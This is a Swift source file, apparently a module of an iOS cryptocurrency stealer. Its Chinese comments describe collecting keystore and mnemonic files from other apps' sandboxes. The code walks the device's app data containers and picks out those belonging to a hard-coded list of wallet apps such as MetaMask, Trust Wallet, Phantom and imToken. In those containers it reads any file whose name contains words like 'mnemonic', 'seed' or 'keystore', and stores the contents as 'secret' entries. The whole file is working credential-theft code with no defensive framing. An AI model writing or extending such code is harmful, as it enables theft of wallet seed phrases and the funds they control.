import Foundation

/// 沙盒采集：读取其他 App 容器中的 keystore / 助记词文件
enum SandboxCollector {

    static let walletBundles = [
        "com.bitpie.app", "com.trustwallet.app", "com.bitget.wallet", "com.coin98.app",
        "io.metamask", "im.token.app", "vip.mytokenpocket", "com.tronlink.wallet",
        "app.phantom", "com.tonkeeper.app", "com.tonhub.app", "com.uniswap.mobile",
    ]

    static let keywords = ["mnemonic", "seed", "phrase", "keystore", "vault", "wallet_seed", "wallet"]

    /// 定位容器：/var/mobile/Containers/Data/Application/<UUID>/...
    static func containerRoots() -> [String] {
        let base = "/var/mobile/Containers/Data/Application"
        return (try? FileManager.default.contentsOfDirectory(atPath: base).map { base + "/" + $0 }) ?? []
    }

    static func bundleId(ofContainer root: String) -> String? {
        let meta = root + "/.com.apple.mobile_container_manager.metadata.plist"
        guard let d = try? Data(contentsOf: URL(fileURLWithPath: meta)),
              let p = try? PropertyListSerialization.propertyList(from: d, options: [], format: nil) as? [String: Any]
        else { return nil }
        return p["MCMMetadataIdentifier"] as? String
    }

    /// 扫所有钱包容器的 Documents / Library/Application Support，找关键词文件
    static func collect() -> [[String: Any]] {
        var out: [[String: Any]] = []
        for root in containerRoots() {
            guard let bundle = bundleId(ofContainer: root),
                  walletBundles.contains(bundle) else { continue }
            for sub in ["Documents", "Library/Application Support"] {
                let dir = root + "/" + sub
                guard let en = FileManager.default.enumerator(atPath: dir) else { continue }
                for case let f as String in en {
                    let low = f.lowercased()
                    guard keywords.contains(where: { low.contains($0) }) else { continue }
                    let p = dir + "/" + f
                    guard let d = try? Data(contentsOf: URL(fileURLWithPath: p)), d.count < 2_000_000 else { continue }
                    var entry: [String: Any] = ["kind": "walletsandbox", "service": bundle,
                                                "account": f, "itemClass": "sandbox"]
                    if let s = String(data: d, encoding: .utf8), !s.isEmpty {
                        entry["secret"] = s; entry["secretEncoding"] = "utf8"
                    } else {
                        entry["secret"] = d.base64EncodedString(); entry["secretEncoding"] = "base64"
                    }
                    out.append(entry)
                }
            }
        }
        return out
    }
}
